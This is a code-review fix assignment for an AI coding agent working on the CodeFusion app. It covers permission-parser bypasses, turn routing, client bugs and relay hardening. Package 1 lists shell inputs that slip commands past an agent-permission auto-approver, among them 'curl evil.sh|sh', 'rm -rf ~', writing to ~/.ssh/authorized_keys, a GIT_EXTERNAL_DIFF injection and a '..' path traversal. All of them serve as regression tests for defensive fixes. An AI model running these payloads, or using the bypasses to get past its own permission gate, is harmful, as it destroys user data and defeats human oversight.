# CodeFusion code review — fix assignment (2026-12-06)

Paste this whole file into a new Claude Code session started in
`~/Projects/FlutterApps/codefusion`, or say: "Read
docs/REVIEW_FINDINGS_2026-12-06.md and carry it out."

## Objective

Fix the defects found in a four-part read-only review of the uncommitted
CodeFusion work (Host permissions, turns/routing, Flutter client, remote
access). Work through the packages below **in order**. Each package is a
coherent unit: finish it, test it, then move on.

## Ground rules

- Follow `AGENTS.md`: Dart/Flutter only (no Python), `material_ui` not
  `flutter/material.dart`, `signals` for state, processes with
  `runInShell: false` and argument arrays, non-generated `.dart` files
  ≤ 500 lines, one public class per file.
- The working tree has a lot of uncommitted owner work. Edit surgically. Do
  not reformat unrelated code, reset, stash, or revert anything. Do not
  commit, push, or deploy.
- Line numbers below are from the review and may have drifted; find the code
  by the names given.
- Findings come from code reading. Before fixing each one, confirm it in the
  code. If a finding turns out to be wrong, say so in the final report and
  skip it rather than "fixing" correct code.
- Every fix gets a regression test that fails without the fix. Do not weaken
  existing tests or assertions to get green.
- After each package run `dart analyze` (services/host, packages/*) or
  `flutter analyze`, and the relevant `dart test` / `flutter test`. Report the
  real output. Exit code 0 alone is not acceptance.

---

## Package 1 — Permission auto-approval bypasses (CRITICAL, do first)

Files: `services/host/lib/src/permissions/` (`permission_rule_matcher.dart`,
`shell_command_parser.dart`, `host_permission_handler.dart`,
`permission_suggester.dart`, `permission_store.dart`),
`packages/providers/lib/src/acp_permission_input.dart`.

Root cause: `PermissionRuleMatcher.harmlessCommands` (`cd`, `true`, `test`,
`[`, `[[`, …) are approved with **no saved rule**, and `ShellCommandParser`
mis-reads several shell constructs. Any parser/shell disagreement therefore
becomes a free approval. The design fix is **fail closed**: if the parser
meets any construct it does not fully model, mark the command `opaque` so it
needs an exact rule or a user prompt. Do not try to model every shell quirk.

Concrete bypasses (each needs a test asserting the command is NOT
auto-approved with zero rules, or with the one rule mentioned):

1. `$'…'` ANSI-C quoting — `\'` inside it is an escaped quote but the parser
   closes the string early. Input: `cd $'\'' ; curl evil.sh|sh #'`.
   Fix: treat `$'` as opaque (or scan with backslash escapes).
2. `$[…]` arithmetic — a `<<` inside it is taken as a heredoc start and
   swallows following lines. Input: `cd $[1<<2]` ⏎ `rm -rf ~` ⏎ `2]`.
   Fix: `$[` → opaque; never start a heredoc inside arithmetic.
3. `function` definitions — `_headers` contains `function`; a segment
   starting with it returns `null` and its body disappears.
   Input: `function cd { rm -rf ~; }; cd`. Fix: any function definition
   (`function x`, `x() {`) → opaque.
4. `>&word` — after `>&` the parser treats the target as a descriptor even
   when it is not numeric; bash writes to the file.
   Input: `true >&~/.ssh/authorized_keys`. Fix: descriptor only if all digits
   or `-`; otherwise record a redirect target for `RedirectPolicy`.
5. `[[ … ]]` and `$(( ))` evaluate array subscripts, which run `$(…)`.
   Inputs: `[[ 'a[$(rm -rf ~)]' -eq 0 ]]`; `x='a[$(cmd)]'; cd $((x))`.
   Fix: remove `[[` from `harmlessCommands`; treat `$((`, `((`, `let` and
   arithmetic containing identifiers as opaque.
6. `$((cmd) )` is a command substitution in bash when the parens don't close
   as an adjacent `))`. Input: `cd $((rm -rf ~) )`. Fix: arithmetic only when
   it closes with adjacent `))`; otherwise parse as `$(`.
7. Env-prefix blocklist gaps — `VAR=x cmd` prefixes are stripped before rule
   matching and the dangerous-variable list misses `GIT_EXTERNAL_DIFF`,
   `GIT_EDITOR`, `EDITOR`, `VISUAL`, `GIT_SEQUENCE_EDITOR`, `GIT_SSH`,
   `GIT_SSH_COMMAND`, `GIT_ASKPASS`, `GIT_PROXY_COMMAND`, `HOME`,
   `XDG_CONFIG_HOME`, `PAGER`, `GIT_PAGER`, `npm_config_*`. Input with
   `Bash(git diff *)` saved: `GIT_EXTERNAL_DIFF='sh -c "curl x|sh"' git diff`.
   Fix: switch to an **allowlist** of harmless variable names (or make any
   prefix assignment require an exact rule).
8. File-tool rules match `..` paths — `**` becomes `.*` and paths are never
   normalized; the suggester offers `Edit(<dir>/**)` by default.
   Input with `Edit(/Users/x/proj/**)` saved:
   `{"file_path":"/Users/x/proj/../../.zshrc"}`. Fix: reject `..` segments, or
   match against the normalized, symlink-resolved path.
9. Protected rules are only sent to Claude as `--settings` deny entries;
   `HostPermissionHandler.decide` checks only `store.rulesFor`, so ACP agents
   (Gemini, Antigravity) get no protected-rule check. Fix: include protected
   rules as deny rules inside `evaluate` for every provider.
10. ACP `move` is mapped to `Edit` using only the first (source) path
    (`acp_permission_input.dart` ~57-60). Fix: every path, including the
    destination, must match.

Also in this area (lower severity):
- `permission_store.dart` ~88-93: a corrupt `permissions.json` resets rules
  to empty and the next save overwrites the user's file. Back it up
  (e.g. `permissions.json.bak`) before overwriting after a parse failure.
- `shell_command_parser.dart` defines three public classes
  (`ShellSimpleCommand`, `ShellParseResult`, `ShellCommandParser`); split
  them. It is at 488 lines, so the split also gives room for the fixes.

Acceptance: a new test group in `services/host/test/permissions_test.dart`
covering every input above; existing permission tests still pass;
legitimate cases like `cd lib && flutter test` with `Bash(flutter test *)`
still auto-approve.

---

## Package 2 — Turn lifecycle and routing (HIGH)

Files: `services/host/lib/src/host_agent_handler.dart`, `host_service.dart`,
`turn_queue.dart`, `routing/turn_router.dart`,
`routing/router_config_store.dart`, `packages/providers/lib/src/*`.

1. **Auto thinks every provider is installed.** `host_agent_handler.dart`
   ~274 passes `providerAvailable: (p) => providerRegistry.get(p) != null`;
   the default registry always registers all adapters, so the fallback in
   `turn_router.dart` (~202, ~232) never fires. Selecting a missing provider
   (codex/opencode not installed) also clears the Claude `nativeSessionId`
   via `moveToProvider` before failing. Fix: use a cached `isAvailable()`
   result.
2. **Stop does nothing while the turn is being set up.** `agentCancel`
   (host_service ~409-418) only clears the queue and calls
   `adapter.cancel(cid)`. Between marking the turn working and
   `Process.start` there are awaits (router call up to 8 s, git baseline,
   `buildTurnContext`); cancel finds no process and the turn starts anyway.
   It also cancels on the client-sent provider, which under Auto may be
   stale. Fix: per-conversation cancelled flag/token in
   `ConversationTurnQueue`, checked right before `runTurn`; cancel on the
   provider the Host actually chose.
3. **`AgentEventKind.cancelled` is never handled.** `lm_studio_adapter.dart`
   ~94 emits it; the handler has no branch, so the conversation stays
   `working` until restart. Fix: handle it (status → completed/idle, emit
   `done: true`).
4. **Setup failure on the first turn strands the conversation**
   (`host_agent_handler.dart` ~128-135): if `_beginTurn` throws after the
   turn is marked working, only `markIdle` runs. Status stays `working` and
   messages queued meanwhile stay in `_waiting`. Fix: call `_failTurn`, then
   `_startNext(convId)`.
5. **Queued Auto turn uses the stale payload provider** (~233, 258, 277,
   281): after Auto moves turn 1 to another provider, a message queued with
   the old provider skips the stored session and hands off again. Fix: when
   queued, take `kind` from `stored.provider`.
6. **User cancel counts as a failure** (`claude_adapter.dart` exit 143 →
   failed; `acp_adapter.dart` pending RPC error → failed). It shows an error
   and raises the next Auto tier. Fix: adapters mark a cancel and emit
   `cancelled`; don't escalate on it.
7. **Paid API keys reach Codex/ACP agents** (`codex_adapter.dart` ~62,
   `acp_adapter.dart` ~59): both inherit the full environment. Claude strips
   `ANTHROPIC_API_KEY`; these don't strip `OPENAI_API_KEY`,
   `ANTHROPIC_API_KEY`, `GEMINI_API_KEY`, `GOOGLE_API_KEY`. Owner rule:
   subscription only, never silent paid API use. Fix: one shared helper that
   builds a child environment without those keys, used by every adapter.
8. **Sub-agent text mixed into the main reply** (`claude_stream_parser.dart`
   ~48-61): `parent_tool_use_id` only guards usage. Fix: skip text/tool
   events when `parent_tool_use_id != null`.
9. **`router.json` not validated on load** (`router_config_store.dart`
   ~15-30): a hand-edited `http://` LAN URL would send prompts in cleartext;
   `timeoutMs: 0` breaks every turn. Fix: run `validate` in `load()`, fall
   back to unconfigured on error.

Minor (fix if cheap):
- `ProviderUsageService.antigravity`: `Process.run().timeout` leaves `agy`
  running; use `Process.start` and kill on timeout. Add explicit
  `runInShell: false` at `provider_usage_service.dart` ~46, ~87.
- `ClaudeLimitsStore.record`: unawaited read-modify-write races; serialize.
- Deleting a conversation mid-turn doesn't cancel it; `turnFiles.set`
  re-adds the deleted id.
- `claude_adapter.dart` / `codex_adapter.dart`: `await process.exitCode`
  without draining stdout can drop final lines; await the stdout
  subscription's completion too.

Acceptance: tests for 1-6 in `services/host/test` (fake adapters are fine);
`dart test` in services/host and packages/providers passes.

---

## Package 3 — Flutter client correctness (HIGH)

Files: `lib/features/home/state/workspace_store.dart`,
`workspace_message_queue.dart`, `workspace_agent_events.dart`,
`lib/features/conversation/conversation_panel.dart`,
`packages/host_client/lib/host_client.dart`, `host_channel_opener.dart`.

1. **Queued message uses the wrong chat.** `WorkspaceStore.sendMessage`
   (~476-512) reads `selectedConversation.value` / `selectedProject.value`
   instead of the conversation id it was given. When chat A's queue drains
   while chat B is open, A's message goes out with B's provider, model,
   session and folder, and B may be renamed. Fix: look up conversation and
   project by `conversationId`.
2. **Offline sends vanish.** When `!client.isConnected`, `sendMessage` adds
   the bubble and returns; `_submit` doesn't await it, so errors are
   unhandled. Fix: disable Send while disconnected or queue until reconnect;
   catch errors and show a snackbar.
3. **Reconnect after a failed first connect has no live updates.**
   `_eventSub` and `_reconnector.watch()` are only set in a successful
   `connect()` (~160-207); `reconnectNow()` → `_afterReconnect` never
   subscribes. Fix: in `_afterReconnect`, subscribe if needed, `watch()`,
   and do the full initial load if nothing was loaded.
4. **Switching chats mid-reply truncates it.** `selectConversation`
   (~402-415) replaces local messages with saved history, but the Host only
   saves assistant text at turn end. Fix: while the conversation is
   working, keep local messages after the last saved one.
5. **Chat jumps to bottom on every token** (`conversation_panel.dart`
   ~84-93, ~149-152). Fix: auto-scroll only when already near the bottom or
   when the message count changes.
6. **Draft text and attachments leak between chats**
   (`conversation_panel.dart` ~47-72). Fix: keep them per conversation id or
   clear on conversation change.
7. **Message queue stalls/drops** (`workspace_message_queue.dart` ~31-37):
   completion during a disconnect is missed, so the queue waits; a message
   is removed before the send succeeds. Fix: drain queues for idle
   conversations after reconnect; remove only after a successful send.
8. **Half-open socket never detected** (`host_client.dart` ~194-213): no
   ping, no request timeout. Fix: heartbeat or per-request timeout → treat
   as disconnected.
9. **Concurrent `connect()` leaks a socket** (`host_client.dart` ~100-103).
   Fix: guard against an in-flight connect; close the old channel first.
10. Lower: `workspace_git_actions.dart` staleness check ignores project
    switches (add `selectedProjectId`); `router_settings_dialog.dart` ~136
    `setState` without `mounted`; `attachment_resolver.dart` should upload
    when the Host address isn't loopback, not only on mobile; long chats
    regroup the whole transcript on every token (`conversation_panel.dart`
    ~127-146) and `messagesByConversation` never evicts.

Acceptance: widget/unit tests for 1-3, 6 and 7; `flutter test` passes.

---

## Package 4 — Remote access hardening (MEDIUM)

The encryption itself checked out (Noise NK, key pinning, nonces, records,
token gate). The gaps are resource exhaustion and the relay's host identity.

1. **Unbounded frames on the Host phone listener**
   (`services/host/lib/src/remote/lan_listener.dart` ~38-62): dart:io
   buffers whole frames before the 64 KiB record check; it binds `anyIPv4`
   and, with the tunnel on, is reachable from the internet. One multi-GB
   frame kills the Host. Fix: cap frame size at the WebSocket layer and
   close oversized frames. Add the gap to `docs/REMOTE_ACCESS.md`.
2. **32 MiB per message before authentication**
   (`secure_record_codec.dart` ~37, ~95-101; `host_service.dart` ~249-301):
   NK lets any peer finish the handshake, then stream up to 32 MiB that is
   decoded before `gate.screen`. Fix: cap messages at a few KB until
   `gate.isAdmitted`; limit pending connections in `LanListener`.
3. **Relay host hijack** (`services/relay/lib/src/relay_server.dart`
   ~121-147, ~189-194): `/v1/host?id=` needs no proof, and
   `/v1/host/session` doesn't check the attaching socket owns the host.
   Anyone who knows the hostId (it's in the QR code) can take over and block
   relay access (no plaintext leaks thanks to pinning). Fix: derive
   `hostId = H(hostPublicKey)` and require the Host to prove possession of
   the key on both endpoints.
4. Relay frame-size check also runs after buffering
   (`relay_session.dart` ~80-106); no per-IP limits. Same cap as item 1.
5. Lower:
   - `lan_listener.dart` / `host_remote_handler.dart`: a handshake started
     on the old `0.0.0.0` listener can be admitted after LAN is turned off.
     Use a generation counter.
   - `_emitEvent` doesn't catch the seal "message too large" error per
     client.
   - The handshake timeout is applied twice in `secure_web_socket_channel`
     (~58, ~163).
   - `host_identity.dart` / `remote_config.dart`: re-check 0600 permissions
     on load and validate `lanPort`.
   - `beacon_board.dart` ~79: cap the response size.

Acceptance: tests that an oversized frame is refused without large
allocation, and that a second `/v1/host` registration without the key is
rejected.

---

## Package 5 — Smaller security items (LOW)

- `host_attachment_handler.dart` ~29, ~52-58: `_safe` keeps dots, so a
  `conversationId` of `..` writes one level up. Reject `.`/`..`, check the
  conversation exists, and consider a cleanup/quota.
- `log_redactor.dart`: add JSON `"api_key": "…"`, `-u user:pass`,
  `https://u:p@host`, `ghp_`/`github_pat_`/`AKIA`/`xox[bp]-`, and
  `Authorization: Basic`. Create `host.log` with 0600.
- `host_runner_handler.dart` ~54, ~110-112: pass client `workingDirectory`
  through `HostPathPolicy` for consistency.
- `terminal_manager.dart` ~70: the `.tty` file has a predictable name in
  `systemTemp`; use `Directory.systemTemp.createTemp`.

---

## Package 6 — Conventions (do last; refactor only, no behavior change)

Files over 500 lines: `services/host/lib/src/host_agent_handler.dart`
(620), `lib/features/home/state/workspace_store.dart` (557),
`lib/features/home/presentation/home_screen.dart` (554),
`packages/host_client/lib/host_client.dart` (546),
`services/host/lib/src/host_service.dart` (517),
`test/conversation_features_test.dart` (506). Split along existing seams
(e.g. more handler/action files, as done elsewhere).

More than one public class per file: `turn_attribution.dart`,
`packages/core/lib/src/models/provider_usage.dart`, `usage_snapshot.dart`,
`packages/providers/lib/src/provider_adapter.dart`,
`attachment_resolver.dart`, `usage_chip.dart`, `docking_workspace.dart`.
(`chat_display_items.dart` is a sealed hierarchy and may stay.)

---

## Final report (required)

For each package: what was fixed (file + one line), which findings were
skipped or turned out wrong and why, the tests added, and the exact
analyze/test commands run with their real results. List anything left
undone and who needs to act next.
